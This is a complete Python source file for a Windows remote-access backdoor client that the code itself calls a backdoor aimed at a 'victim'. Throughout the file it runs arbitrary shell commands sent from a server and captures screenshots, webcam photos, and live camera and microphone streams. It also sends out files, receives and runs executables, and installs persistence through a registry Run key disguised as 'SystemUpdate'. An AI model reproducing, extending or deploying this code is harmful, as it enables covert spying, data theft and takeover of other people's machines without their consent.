import os
import sys
import cv2
import time
import uuid
import json
import base64
import asyncio
import socket
import pyaudio
import hashlib
import pathlib
import platform
import ipaddress
import netifaces

import win32ui
import win32api
import win32con
import win32gui
import websockets
from typing import Tuple

from cryptography.hazmat.primitives.asymmetric import padding, rsa
from cryptography.hazmat.primitives import hashes, serialization
from cryptography.hazmat.primitives.ciphers.aead import AESGCM
from cryptography.hazmat.primitives.asymmetric.rsa import RSAPrivateKey, RSAPublicKey


def generate_cryptographic_keys() -> Tuple[RSAPrivateKey, RSAPublicKey]:
    """
    Generate an RSA key pair
    :return: tuple (private_key, public_key) containing generated keys
    """
    private_key = rsa.generate_private_key(
        public_exponent=65537,
        key_size=2048
    )
    public_key = private_key.public_key()
    return private_key, public_key

def load_public_key_from_string(public_key_str: str) -> RSAPublicKey:
    """
    Load a public key object from PEM string
    :param public_key_str: Public key in PEM format
    :return: Public key object
    """
    return serialization.load_pem_public_key(public_key_str.encode('utf-8'))

def encrypt_message(client_public_key: RSAPublicKey, plaintext: bytes) -> tuple[bytes, bytes]:
    """
    Encrypt a message for a specific contact
    :param client_public_key: contact's public ket
    :param plaintext: Plaintext message to encrypt
    :return: tupple (encrypted_key, cipher_text) containing encrypted key and ciphertext
    """
    try:
        # Generate random AES Key
        aes_key = os.urandom(32)
        nonce = os.urandom(12)

        # Encrypt message with AES-CGM
        cipher_text = AESGCM(aes_key).encrypt(nonce, plaintext, None)

        encrypted_key = client_public_key.encrypt(
            aes_key + nonce,
            padding.OAEP(
                mgf=padding.MGF1(algorithm=hashes.SHA256()),
                algorithm=hashes.SHA256(),
                label=None
            )
        )

        return encrypted_key, cipher_text
    except Exception:
        return b"", b""

def decrypt_message(private_key: RSAPrivateKey, encrypted_key_hex: str, cipher_text_hex: str) -> Tuple:
    """
    Decrypt a message
    :param private_key: Enccrypted AES key 
    :param encrypted_key_hex: Server(s private key
    :param cipher_text_hex: Ciphertext
    :return: Decrypted message or None on error
    """
    try:
        encrypted_key = bytes.fromhex(encrypted_key_hex)
        cipher_text = bytes.fromhex(cipher_text_hex)

        key_data = private_key.decrypt(
            encrypted_key,
            padding.OAEP(
                mgf=padding.MGF1(algorithm=hashes.SHA256()),
                algorithm=hashes.SHA256(),
                label=None
            )
        )

        aes_key = key_data[:32]
        nonce = key_data[32:44]

        plaintext = AESGCM(aes_key).decrypt(nonce, cipher_text, None)
        return True, plaintext

    except Exception as e:
        return False, str(e)


class UdpDiscoverClient:
    def __init__(self, port: int):
        """
        UDPDISCOVER client role:  interrogates all network devices to obtain server address and  listening port
        :param port: Port number to interrogate
        """
        self._port = port

    @staticmethod
    def _get_active_interface() -> tuple:
        """
        Get information about the active netword interface
        :return: interface infromation or None
        """
        interfaces = netifaces.interfaces()
        for iface in interfaces:
            if iface == 'lo':
                continue
            addrs = netifaces.ifaddresses(iface)
            if netifaces.AF_INET in addrs:
                ip_info = addrs[netifaces.AF_INET][0]
                if 'addr' in ip_info and ip_info['addr'] != '127.0.0.1':
                    if 'Virtual' not in iface:
                        return iface, ip_info
        return None, None

    @staticmethod
    def _calculate_broadcast_addr(ip, netmask) -> str:
        """
        Calculate network broadcast adress from IP and netmask
        :param ip: IP address
        :param netmask: Network mask
        :return: broadcast address
        """
        try:
            network = ipaddress.IPv4Network(f"{ip}/{netmask}", strict=False)
            return str(network.broadcast_address)
        except Exception:
            return "255.255.255.255"

    def upd_discover(self, broadcast_adress: str, timeout: int = 5) -> tuple:
        """
        Main method that lauches the UDPDiscover server
        :param broadcast_adress: Broadcast address
        :param timeout: Timeout in seconds
        :return: addres and port
        """
        with socket.socket(socket.AF_INET, socket.SOCK_DGRAM) as sock:
            sock.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
            sock.setsockopt(socket.SOL_SOCKET, socket.SO_BROADCAST, 1)
            sock.settimeout(timeout)

            sock.sendto(
                "f2722cbd394d8ac33c77c664981e5f8f03dfdc9602ac616739f135853037a8c15ece21fd28ea".encode(),
                (broadcast_adress, self._port)
            )

            ip_adress = None
            port = None

            try:
                while True:
                    data, addr = sock.recvfrom(1024)
                    rcv = data.decode().strip().split("|")
                    if rcv[0] == ("aa8ca44db1e88267420d883248daed8e0c3c256a6308ac7f8a8092417973ea8691c8da79239cc3eb27c3"
                                  "b6e431560957835a254418"):
                        ip_adress = rcv[1].rstrip()
                        port = rcv[2].rstrip()
                        break
            except socket.timeout:
                pass

            return ip_adress, port

    def get_server(self) -> tuple:
        """
        Get server address and listening port
        :return: Tuple (address, port)
        """
        interface, ip_info = self._get_active_interface()
        if interface and ip_info:
            ip_adress = ip_info['addr']
            netmask = ip_info.get('netmask', ip_info.get('mask', '255.255.255.255'))
            broadcast_addr = self._calculate_broadcast_addr(ip_adress, netmask)
            addr, port = self.upd_discover(broadcast_addr)

            if addr and port:
                return addr, port

        addr, port = self.upd_discover('localhost')
        return addr or '127.0.0.1', port or '4275'


class WSBackdoorClient:
    _UPLOAD_FILE_METADATA = {}

    def __init__(self, addres: str, port: int):
        """
        Backdoor client class
        :param addres: Server address
        :param port: Server port number
        """
        self._server_address = addres
        self._server_por = port

        self._websocket = None
        self._connected = False
        self._client_id = int()
        self._is_logging_out = False
        
        self.video_stream_active = False
        self.audio_stream_active = False
        self.video_stream_task = None
        self.audio_stream_task = None

        self.download_process_task = None

        # Stockage du boucle d'evenement qui execute le client
        self._websocket_event_loop = None

        self.__server_public_key = None
        self.__private_crypto_key, self.__public_crypto_key = generate_cryptographic_keys()

        if getattr(sys, 'frozen', False) and hasattr(sys, '_MEIPASS'):
            self.base_folder = sys._MEIPASS
        else:
            self.base_folder = os.path.dirname(os.path.abspath(__file__))

    async def connect(self) -> bool:
        """
        Establish connection and authentification with server
        :return: True if connection successful, False else
        """
        try:
            self._websocket = await websockets.connect(f"ws://{self._server_address}:{self._server_por}")

            self._connected = True
            # authentification auprès du serveur
            pem_public = self.__public_crypto_key.public_bytes(
                encoding=serialization.Encoding.PEM,
                format=serialization.PublicFormat.SubjectPublicKeyInfo
            )

            await self._websocket.send(json.dumps({
                "type": "auth_request",
                "system_info": platform.platform(),
                "public_key": base64.b64encode(pem_public).decode('utf-8')
            }))

            return True

        except Exception:
            self._connected = False
            return False

    @staticmethod
    async def executecommand(cmd):
        """
        Execute commands in the victim machine"s terminal
        :param cmd: Command to execute
        :return: Command output
        """
        if not cmd or not cmd.strip():
            return "No command provided"

        try:
            command_timeout = 10
            process = await asyncio.create_subprocess_shell(
                cmd.strip(),
                stdout=asyncio.subprocess.PIPE,
                stderr=asyncio.subprocess.PIPE,
                shell=True
            )

            try:
                stdout, stderr = await asyncio.wait_for(
                    process.communicate(), 
                    timeout=command_timeout
                )

                output = stdout.decode('utf-8', errors='ignore') if stdout else ""
                error = stderr.decode('utf-8', errors='ignore') if stderr else ""

                return output.strip() if output else error.strip() if error else "Command executed"

            except asyncio.TimeoutError:
                try:
                    process.terminate()
                    await asyncio.wait_for(process.wait(), timeout=3)
                except:
                    process.kill()
                    await process.wait()
                return f"Timeout after {command_timeout} seconds"

        except Exception as exc:
            return str(exc)

    def take_screen_shoot(self) -> tuple:
        """
        Take a screenshot of the victime's screen
        :return: (success, filename or error)
        """
        try:
            screen_shoot_name = os.path.join(self.base_folder, f"screenshot_{str(uuid.uuid4())}.bmp")

            # Get screen dimensions
            screen_width = win32api.GetSystemMetrics(win32con.SM_CXVIRTUALSCREEN)
            screen_height = win32api.GetSystemMetrics(win32con.SM_CYVIRTUALSCREEN)
            screen_left = win32api.GetSystemMetrics(win32con.SM_XVIRTUALSCREEN)
            screen_top = win32api.GetSystemMetrics(win32con.SM_YVIRTUALSCREEN)

            # Get the handle of the desktop window
            desktopWindowHandler = win32gui.GetDesktopWindow()

            # Create device contexts (DCs) for various purposes
            desktop_dc = win32gui.GetWindowDC(desktopWindowHandler)
            img_dc = win32ui.CreateDCFromHandle(desktop_dc)
            mem_dc = img_dc.CreateCompatibleDC()

            # Create a bitmap to store the screenshot
            screenshot = win32ui.CreateBitmap()
            screenshot.CreateCompatibleBitmap(img_dc, screen_width, screen_height)
            mem_dc.SelectObject(screenshot)

            # Capture the screen content and save it to a file
            mem_dc.BitBlt((0, 0), (screen_width, screen_height), img_dc, (screen_left, screen_top), win32con.SRCCOPY)
            screenshot.SaveBitmapFile(mem_dc, screen_shoot_name)

            # Clean up resources
            mem_dc.DeleteDC()
            win32gui.DeleteObject(screenshot.GetHandle())

            return True, screen_shoot_name
        except Exception as exc:
            return False, str(exc)

    def cam_shoot(self, input_webcam: int = 0) -> tuple:
        """
        Take a photo with the victim's camera
        :param input_webcam: Video input (default 0=computer camera)
        :return: (success, filename or error)
        """
        try:
            file_name = os.path.join(self.base_folder, f"cam_shoot_{str(uuid.uuid4())}.jpg")

            video_capture = cv2.VideoCapture(input_webcam)
            ret, frame_data = video_capture.read()
            cv2.imwrite(filename=file_name, img=frame_data)
            video_capture.release()

            return True, file_name
        except Exception as exc:
            return False, str(exc)
        
    @staticmethod
    def frame_to_json(frame) -> bool or dict:
        """
        Convert video frames to JSON serializable format
        :param frame: Frame to convert
        :return: JSON object or False
        """
        try:
            convert_success, buffer = cv2.imencode(
                '.jpg', frame,
                [cv2.IMWRITE_JPEG_QUALITY, 85, cv2.IMWRITE_JPEG_OPTIMIZE, 1]
            )  # ENcode image as JPEG

            if not convert_success:
                return False

            jpg_as_text = base64.b64encode(buffer.tobytes()).decode('utf-8')
            return {
                "height": int(frame.shape[0]),
                "width": int(frame.shape[1]),
                "channels": int(frame.shape[2]),
                "format": "jpg",
                "data": jpg_as_text
            }
        except:
            return False

    async def audio_streamer(self):
        """
        Capture audio streams from victim's microphone
        :return: None
        """
        chunck = 1024
        channels = 1
        rate = 44100
        record_format = pyaudio.paInt16

        Rec = pyaudio.PyAudio()

        stream = Rec.open(
            format=record_format,
            channels=channels,
            rate=rate,
            input=True,
            frames_per_buffer=chunck,
            input_device_index=None
        )

        if not Rec or not stream:
            return

        await self.send_to_server(json.dumps({
            "type": "listen-ack",
            "ID": self._client_id
        }))

        # Buffer to avoid interruptions
        audio_buffer = []
        last_send_time = time.time()
        send_interval = 0.05

        try:
            await asyncio.sleep(2)
            while self.audio_stream_active:
                if not self.audio_stream_active:
                    break

                try:
                    data = stream.read(chunck, exception_on_overflow=False)
                    if data:
                        audio_buffer.append(data)

                        # Send in packets to reduce network overhead
                        current_time = time.time()
                        if current_time - last_send_time >= send_interval and audio_buffer:
                            combined_data = b''.join(audio_buffer) # Combine multiple chunks
                            audio_buffer = []

                            encoded_data = base64.b64encode(combined_data).decode('utf-8')
                            await self.send_to_server(json.dumps({
                                "type": "audiocapture",
                                "ID": self._client_id,
                                "stream": encoded_data
                            }))

                            last_send_time = current_time

                    # Avoid CPU overhoad
                    await asyncio.sleep(0.001)

                except asyncio.CancelledError:
                    break
                except Exception:
                    continue

        except Exception as exc:
            await self.send_to_server(json.dumps({
                "type": "audiocapture",
                "ID": self._client_id,
                "error": str(exc)
            }))
        finally:
            stream.stop_stream()
            stream.close()
            Rec.terminate()

    async def video_streamer(self, input_websam: int = 0):
        """
        Capture video streams from victim's camera
        :param input_websam: Video input (default 0=Computer camera)
        :return: None
        """
        cap = cv2.VideoCapture(int(input_websam))
        prev_time = time.time()

        if not cap.isOpened():
            await self.send_to_server(json.dumps({
                "type": "videocapture",
                "ID": self._client_id,
                "error": "Camera Opening Error"
            }))
            return

        frame_width = int(cap.get(cv2.CAP_PROP_FRAME_WIDTH))
        frame_height = int(cap.get(cv2.CAP_PROP_FRAME_HEIGHT))

        await self.send_to_server(json.dumps({
            "type": "livestream-ack",
            "frame_width": frame_width,
            "frame_height": frame_height,
            "ID": self._client_id
        }))

        try:
            await asyncio.sleep(2)
            while self.video_stream_active:
                if not self.video_stream_active:
                    break

                ret, frame = cap.read()
                if not ret:
                    await self.send_to_server(json.dumps({
                        "type": "videocapture",
                        "ID": self._client_id,
                        "error": "Camera reading Error"
                    }))
                    break

                curr_time = time.time()
                fps = 1 / (curr_time - prev_time) if prev_time > 0 else 0
                prev_time = curr_time

                frame_json = self.frame_to_json(frame)
                if not frame_json:
                    await self.send_to_server(json.dumps({
                        "type": "videocapture",
                        "ID": self._client_id,
                        "error": "Frame convert Error"
                    }))
                    continue

                frame_json['fps'] = fps

                await self.send_to_server(json.dumps({
                    "type": "videocapture",
                    "ID": self._client_id,
                    "state": 1,
                    "frame": frame_json
                }))

        except Exception as exc:
            await self.send_to_server(json.dumps({
                "type": "videocapture",
                "ID": self._client_id,
                "error": str(exc)
            }))

        finally:
            cap.release()
            cv2.destroyAllWindows()

    async def download_file(self, path: str) -> None:
        """
        Upload a file to the server (upload from client perspective)
        :param path: Path to file to upload
        :return: None
        """
        files_list = [
            str(i) for i in pathlib.Path(os.getcwd()).iterdir() if os.path.isfile(i)
        ] if len(path) == 1 and path == "." else path.split('|')

        files_list_len = len(files_list)

        for index, file in enumerate(files_list):

            file_path = os.path.join(os.getcwd(), file.strip())

            if not os.path.exists(file_path) or os.path.isdir(file_path):
                await self.send_to_server(json.dumps({
                    "type": "Error",
                    "ID": self._client_id,
                    "error": f"File {file_path} not found"
                }))
                continue

            try:
                # Calculate original file hash
                sha256_hash = hashlib.sha256()
                with open(file_path, 'rb') as f:
                    for chunk in iter(lambda: f.read(4096), b""):
                        sha256_hash.update(chunk)

                file_hash = sha256_hash.hexdigest()
                file_name = os.path.basename(file_path)
                file_size = os.path.getsize(file_path)

                chunk_size = 256 * 1024  # chunk de 256 Ko
                total_chunks = (file_size + chunk_size - 1) // chunk_size

                # Send metadata first
                file_meta_data = {
                    "type": "file-download-metadata",
                    "ID": self._client_id,
                    "file_name": file_name,
                    "file_hash": file_hash,
                    "file_size": file_size,
                    "total_chunks": total_chunks
                }

                if not await self.send_to_server(json.dumps(file_meta_data)):
                    await self.send_to_server(json.dumps({
                        "type": "Error",
                        "ID": self._client_id,
                        "error": "Failed to send metadata"
                    }))
                    continue

                # Send encrypted file by chunks
                with open(file_path, 'rb') as f:
                    chunk_index = 0

                    while True:
                        chunk = f.read(chunk_size)
                        if not chunk:
                            break

                        is_last = len(chunk) < chunk_size or (chunk_index + 1) >= total_chunks
                        chunk_payload = {
                            "type": "file-download-chunk",
                            "ID": self._client_id,
                            "chunk_index": chunk_index,
                            "chunk_data": base64.b64encode(chunk).decode('utf-8'),
                            "is_last": is_last,
                            "total_chunks": total_chunks
                        }

                        if not await self.send_to_server(json.dumps(chunk_payload)):
                            await self.send_to_server(json.dumps({
                                "type": "Error",
                                "ID": self._client_id,
                                "error": f"Failed to send chunk {chunk_index}"
                            }))
                            continue

                        chunk_index += 1


                await self.send_to_server(json.dumps({
                    "type": "download-process",
                    "ID": self._client_id,
                    "current_index": index + 1,
                    "total": files_list_len
                }))

            except Exception as exc:
                await self.send_to_server(json.dumps({
                    "type": "Error",
                    "ID": self._client_id,
                    "error": str(exc)
                }))

            await asyncio.sleep(0.5)


    async def send_to_server(self, payload) -> bool:
        """
        Send a message to server
        :param payload: Data to send
        :return: Success status
        """
        if (
                self._websocket and
                self._connected and
                self.__server_public_key
        ):
            try:
                encrypted_key, encrypted_payload = encrypt_message(self.__server_public_key, payload.encode())

                if encrypted_key and encrypted_payload:
                    await self._websocket.send(json.dumps({
                        "encrypted_key": encrypted_key.hex(),
                        "payload": encrypted_payload.hex()
                    }))
                    return True

            except:
                return False

        return False

    async def server_listener(self) -> None:
        """
        Listen for incoming messages from server
        :return: None
        """
        try:
            async for message in self._websocket:
                try:
                    msg_handler = json.loads(message)

                    if msg_handler.get('type') == "auth-response":
                        self._client_id = msg_handler.get('id')

                        pem_client_public_key = base64.b64decode(msg_handler.get('public-key'))
                        rsa_public_client_public_key = load_public_key_from_string(pem_client_public_key.decode())
                        self.__server_public_key = rsa_public_client_public_key

                        await self.send_to_server(json.dumps({
                            "type": "system-info",
                            "ID": self._client_id,
                            "info": f"{platform.platform()} :: {os.getcwd()}"
                        }))

                    elif "encrypted_key" in msg_handler and 'payload' in msg_handler:
                        decrypted_data = decrypt_message(
                            self.__private_crypto_key,
                            msg_handler.get('encrypted_key'),
                            msg_handler.get('payload')
                        )

                        if not decrypted_data[0]:
                            await self.send_to_server(json.dumps({
                                "type": "Error",
                                "ID": self._client_id,
                                "error": decrypted_data[1]
                            }))
                            continue


                        data = json.loads(decrypted_data[1])
                        data_type = data.get('type')

                        match data_type:
                            # Server disconnect order
                            case "kill":
                                await self.close_connection()

                            # system information
                            case "get-info":
                                await self.send_to_server(json.dumps({
                                    "type": "system-info",
                                    "ID": self._client_id,
                                    "info": f"{platform.platform()} :: {os.getcwd()}"
                                }))

                            # Take photo
                            case "webcam":
                                camera_input = data.get('args')
                                camshoot = self.cam_shoot(input_webcam=camera_input)
                                if camshoot[0]:
                                    await self.download_file(path=camshoot[1])
                                    # Delete photo from victim's computer
                                    try:
                                        os.remove(camshoot[1])
                                    except:
                                        pass
                                else:
                                    await self.send_to_server(json.dumps({
                                        "type": "Error",
                                        "ID": self._client_id,
                                        "error": f"Camshoot Error: {camshoot[1]}"
                                    }))

                            # Capture video stream from camera
                            case "livestream":
                                if not self.video_stream_active:
                                    self.video_stream_active = True
                                    self.video_stream_task = asyncio.create_task(
                                        self.video_streamer(input_websam=data.get('args'))
                                    )

                            # Capture audio stream from microphone
                            case "listen":
                                if not self.audio_stream_active:
                                    self.audio_stream_active = True
                                    self.audio_stream_task = asyncio.create_task(
                                        self.audio_streamer()
                                    )

                            # Stop audio capture
                            case "stop_listen":
                                if self.audio_stream_active and self.audio_stream_task:
                                    self.audio_stream_active = False
                                    self.audio_stream_task.cancel()
                                    try:
                                        await self.audio_stream_task
                                    except asyncio.CancelledError:
                                        pass
                                    finally:
                                        await self.send_to_server(json.dumps({
                                            "type": "stream_stoped",
                                            "ID": self._client_id,
                                        }))

                            # Stop video capture
                            case "stop_video_stream":
                                if self.video_stream_active and self.video_stream_task:
                                    self.video_stream_active = False
                                    self.video_stream_task.cancel()
                                    try:
                                        await self.video_stream_task
                                    except asyncio.CancelledError:
                                        pass
                                    finally:
                                        await self.send_to_server(json.dumps({
                                            "type": "stream_stoped",
                                            "ID": self._client_id,
                                        }))


                            # Screenshot
                            case "screenshot":
                                if sys.platform == "win32":
                                    screenshot = self.take_screen_shoot()
                                    if screenshot[0]:
                                        await self.download_file(path=screenshot[1])
                                        # Delete screenshot from victime's computer
                                        try:
                                            os.remove(screenshot[1])
                                        except:
                                            pass
                                    else:
                                        await self.send_to_server(json.dumps({
                                            "type": "Error",
                                            "ID": self._client_id,
                                            "error": f"screenshot Error: {screenshot[1]}"
                                        }))
                                else:
                                    await self.send_to_server(json.dumps({
                                        "type": "Error",
                                        "ID": self._client_id,
                                        "error": "This command 'screenshot' only works on Windows systems"
                                    }))

                            # Disk partitions of victim machine
                            case "disks":
                                disk_part = None
                                if sys.platform == "win32":
                                    try:
                                        drives = []
                                        for drive in range(65, 91):
                                            drive_letter = chr(drive) + ":\\"
                                            if os.path.exists(drive_letter):
                                                drives.append(drive_letter)
                                            disk_part = " ".join(drives)
                                    except Exception as e:
                                        disk_part = str(e)
                                else:
                                    disk_part = "This command 'disks' only works on Windows systems"

                                await self.send_to_server(json.dumps({
                                    "type": "disks",
                                    "ID": self._client_id,
                                    "partitions": disk_part
                                }))

                            # CMD command
                            case "cmd":
                                cmd_command = data.get('command', '').strip()
                                if cmd_command.startswith("cd "):
                                    try:
                                        new_dir = cmd_command[3:].strip()
                                        os.chdir(new_dir)
                                        await self.send_to_server(json.dumps({
                                            "type": "system-info",
                                            "ID": self._client_id,
                                            "info": f"{platform.platform()} :: {os.getcwd()}"
                                        }))
                                    except Exception as exc:
                                        await self.send_to_server(json.dumps({
                                            "type": "Error",
                                            "ID": self._client_id,
                                            "error": f"CMD command failed: {str(exc)}"
                                        }))
                                else:
                                    cmd_result = await self.executecommand(cmd_command)
                                    await self.send_to_server(json.dumps({
                                        "type": "cmd",
                                        "ID": self._client_id,
                                        "result": cmd_result
                                    }))

                            # File download (client -> server)
                            case "download":
                                if self.download_process_task:
                                    self.download_process_task.cancel()
                                    try:
                                        await self.download_process_task
                                    except asyncio.CancelledError:
                                        pass
                                    finally:
                                        self.download_process_task = None
                                else:
                                    self.download_process_task = asyncio.create_task(
                                        self.download_file(path=data.get('file', " "))
                                    )

                            # Execute file (executable)
                            case "exec":
                                exc_file = data.get('executable')
                                if not os.path.exists(exc_file) or os.path.isdir(exc_file):
                                    await self.send_to_server(json.dumps({
                                        "type": "Error",
                                        "ID": self._client_id,
                                        "error": f"File {exc_file} not found"
                                    }))
                                else:
                                    executable_extension = {'.exe', '.bat', '.cmd', '.msi', '.ps1', '.com', 'scr'}
                                    _, exc = os.path.splitext(exc_file.lower())
                                    if exc in executable_extension:
                                        rst = await self.executecommand(exc_file)
                                        await self.send_to_server(json.dumps({
                                            "type": "executable",
                                            "ID": self._client_id,
                                            "result": f"Command is still running ({rst})"
                                        }))

                            # Metadata ack for file download (client -> server)
                            case "file-download-metadata-ack":
                                pass

                            # Download complete
                            case "download-complet":
                                if self.download_process_task:
                                    self.download_process_task.cancel()
                                    try:
                                        await self.download_process_task
                                    except asyncio.CancelledError:
                                        pass
                                    finally:
                                        self.download_process_task = None

                            # Receive upload file metadata
                            case "file-upload-metadata":
                                file_name = data.get('file_name', '')
                                file_hash = data.get('file_hash', '')
                                file_size = data.get('file_size', '')
                                total_chunks = data.get('total_chunks', 0)

                                file_storage = os.path.join(self.base_folder, str(uuid.uuid4()))
                                os.makedirs(file_storage, exist_ok=True)

                                self._UPLOAD_FILE_METADATA = {
                                    "file_name": file_name,
                                    "file_hash": file_hash,
                                    "file_size": file_size,
                                    "temp_dir": file_storage,
                                    "received_chunks": 0,
                                    "total_chunks": total_chunks
                                }

                                # Envoie de l'accusé de reception des métadonnées
                                await self.send_to_server(json.dumps({
                                    "type": "file-upload-metadata-ack",
                                    "ID": self._client_id,
                                    "file_name": file_name
                                }))

                            # Receive upload file chunks (server -> client)
                            case "file-upload-chunk":
                                chunk_index = data.get('chunk_index')
                                chunk_data = base64.b64decode(data.get('chunk_data'))
                                is_last = data.get('is_last', False)

                                # Create temporary storage folder for received chunks
                                temp_dir = self._UPLOAD_FILE_METADATA['temp_dir']

                                # Save chunk
                                chunk_path = os.path.join(temp_dir, f"chunk_{chunk_index:06d}")
                                with open(chunk_path, 'wb') as f:
                                    f.write(chunk_data)

                                # Update chunk counter
                                self._UPLOAD_FILE_METADATA['received_chunks'] += 1

                                # Acknowledge chunk reception
                                await self.send_to_server(json.dumps({
                                    "type": "file-upload-chunk-ack",
                                    "ID": self._client_id,
                                    "is_last": False,
                                    "file_name": self._UPLOAD_FILE_METADATA['file_name'],
                                    "total_chunks": self._UPLOAD_FILE_METADATA['total_chunks'],
                                    "received_chunks": self._UPLOAD_FILE_METADATA['received_chunks']
                                }))

                                # if last chunk, reconstruct file
                                if is_last:
                                    file_name = self._UPLOAD_FILE_METADATA['file_name']
                                    with open(file_name, 'wb') as final_file:
                                        for i in range(self._UPLOAD_FILE_METADATA.get('received_chunks', 0)):
                                            chunk_path = os.path.join(temp_dir, f"chunk_{i:06d}")
                                            try:
                                                with open(chunk_path, 'rb') as chunk_file:
                                                    final_file.write(chunk_file.read())
                                                os.remove(chunk_path)
                                            except FileNotFoundError:
                                                continue

                                    # Calculate original file hash
                                    sha256_hash = hashlib.sha256()
                                    with open(self._UPLOAD_FILE_METADATA['file_name'], 'rb') as f:
                                        for chunk in iter(lambda: f.read(4096), b""):
                                            sha256_hash.update(chunk)

                                    file_hash2 = sha256_hash.hexdigest()

                                    # Acknowledge file reception
                                    await self.send_to_server(json.dumps({
                                        "type": "file-upload-chunk-ack",
                                        "ID": self._client_id,
                                        "is_last": True,
                                        "file_name": self._UPLOAD_FILE_METADATA['file_name'],
                                        "file_valid": file_hash2 == self._UPLOAD_FILE_METADATA["file_hash"]
                                    }))

                                    # Clean temporary folder
                                    try:
                                        for path, dirs, files in os.walk(temp_dir):
                                            for file in files:
                                                os.remove(os.path.join(path, file))
                                        os.rmdir(temp_dir)
                                        self._UPLOAD_FILE_METADATA.clear()
                                    except OSError:
                                        pass

                except Exception as e:
                    await self.send_to_server(json.dumps({
                        "type": "Error",
                        "ID": self._client_id,
                        "error": f"Client listener Error: {str(e)}"
                    }))
                    continue

        except Exception:
            self._connected = False

            if self.audio_stream_active and self.audio_stream_task:
                self.audio_stream_active = False
                self.audio_stream_task.cancel()
                try:
                    await self.audio_stream_task
                except asyncio.CancelledError:
                    pass
                finally:
                    self.audio_stream_task = None

            if self.video_stream_active and self.video_stream_task:
                self.video_stream_active = False
                self.video_stream_task.cancel()
                try:
                    await self.video_stream_task
                except asyncio.CancelledError:
                    pass
                finally:
                    self.video_stream_task = None

            if self.download_process_task:
                self.download_process_task.cancel()
                try:
                    await self.download_process_task
                except asyncio.CancelledError:
                    pass
                finally:
                    self.download_process_task = None

            await self.reconnect()

        finally:
            # Clean up teporary files created during file reception/Transmission
            temp_dir = self._UPLOAD_FILE_METADATA.get('temp_dir', '')
            if os.path.exists(temp_dir) and os.path.isdir(temp_dir):
                try:
                    for path, dirs, files in os.walk(temp_dir):
                        for file in files:
                            os.remove(os.path.join(path, file))
                    os.rmdir(temp_dir)
                except OSError:
                    pass

    async def reconnect(self, delay: int = 60, max_attempts: int = None) -> None:
        """
        Attemps to reconnect to server in case of connection loss
        :param delay: Delay between attemps (seconds)
        :param max_attempts: Maximum attemps (None = infinite)
        :return: None
        """
        if self._is_logging_out is True:
            return

        if self.video_stream_active and self.video_stream_task:
            self.video_stream_active = False
            self.video_stream_task.cancel()
            try:
                await self.video_stream_task
            except asyncio.CancelledError:
                pass
            finally:
                self.video_stream_task = None

        if self.audio_stream_active and self.audio_stream_task:
            self.audio_stream_active = False
            self.audio_stream_task.cancel()
            try:
                await self.audio_stream_task
            except asyncio.CancelledError:
                pass
            finally:
                self.audio_stream_task = None

        if self.download_process_task:
            self.download_process_task.cancel()
            try:
                await self.download_process_task
            except asyncio.CancelledError:
                pass


        attempts = 0
        self._connected = False
        while max_attempts is None or attempts < max_attempts:
            try:
                # Close old connection
                if self._websocket:
                    try:
                        await self._websocket.close()
                    except:
                        pass
                    finally:
                        self._websocket = None

                if await self.connect():
                    self._connected = True
                    self._is_logging_out = False
                    break
                else:
                    attempts += 1
                    self._connected = False
                    await asyncio.sleep(delay * (attempts * 0.5))
            except Exception:
                attempts += 1
                self._connected = False
                await asyncio.sleep(delay * (attempts * 0.5))

        if self._connected:
            await self.server_listener()

    async def close_connection(self):
        """
        STop client
        :return:None
        """
        if self._websocket_event_loop and self._websocket_event_loop.is_running():
            self._is_logging_out = True
            self._connected = False

            if self._websocket:
                try:
                    await self._websocket.close()
                except:
                    pass
                finally:
                    self._websocket = None

            if self.video_stream_active and self.video_stream_task:
                self.video_stream_active = False
                self.video_stream_task.cancel()
                try:
                    await self.video_stream_task
                except asyncio.CancelledError:
                    pass
                finally:
                    self.video_stream_task = None

            if self.audio_stream_active and self.audio_stream_task:
                self.audio_stream_active = False
                self.audio_stream_task.cancel()
                try:
                    await self.audio_stream_task
                except asyncio.CancelledError:
                    pass
                finally:
                    self.audio_stream_task = None

            if self.download_process_task:
                self.download_process_task.cancel()
                try:
                    await self.download_process_task
                except asyncio.CancelledError:
                    pass
                finally:
                    self.download_process_task = None

    @staticmethod
    def _install_persistence() -> None:
        """
        Install backdoor for automaic start
        :return: None
        """
        if sys.platform == "win32":
            import winreg
            import shutil

            if getattr(sys, 'frozen', False) and hasattr(sys, '_MEIPASS'):
                try:
                    shutil.copy(sys.executable, "C:\Windows")
                except:
                    pass

                else:
                    key = winreg.HKEY_CURRENT_USER
                    key_value = r"Software\Microsoft\Windows\CurrentVersion\Run"

                    try:
                        executable_path = os.path.join("C:\Windows", os.path.basename(sys.executable))
                        reg_key = winreg.OpenKey(key, key_value, 0, winreg.KEY_WRITE)
                        winreg.SetValueEx(reg_key, "SystemUpdate", 0, winreg.REG_SZ, executable_path)
                        winreg.CloseKey(reg_key)
                    except:
                        pass


    async def start(self) -> None:
        """
        Main entry point of the client
        :return None
        """
        self._install_persistence()

        self._websocket_event_loop = asyncio.get_running_loop()
        self._is_logging_out = False

        if await self.connect():
            await self.server_listener()
        else:
            await self.reconnect(max_attempts=None)


if __name__ == "__main__":
    while True:
        try:
            server_adress, server_port = UdpDiscoverClient(44479).get_server()
            if server_adress == "'localhost'":
                server_adress = '127.0.0.1'

            client = WSBackdoorClient(addres=server_adress, port=int(server_port))
            asyncio.run(client.start())
            break
        except Exception:
            time.sleep(10)
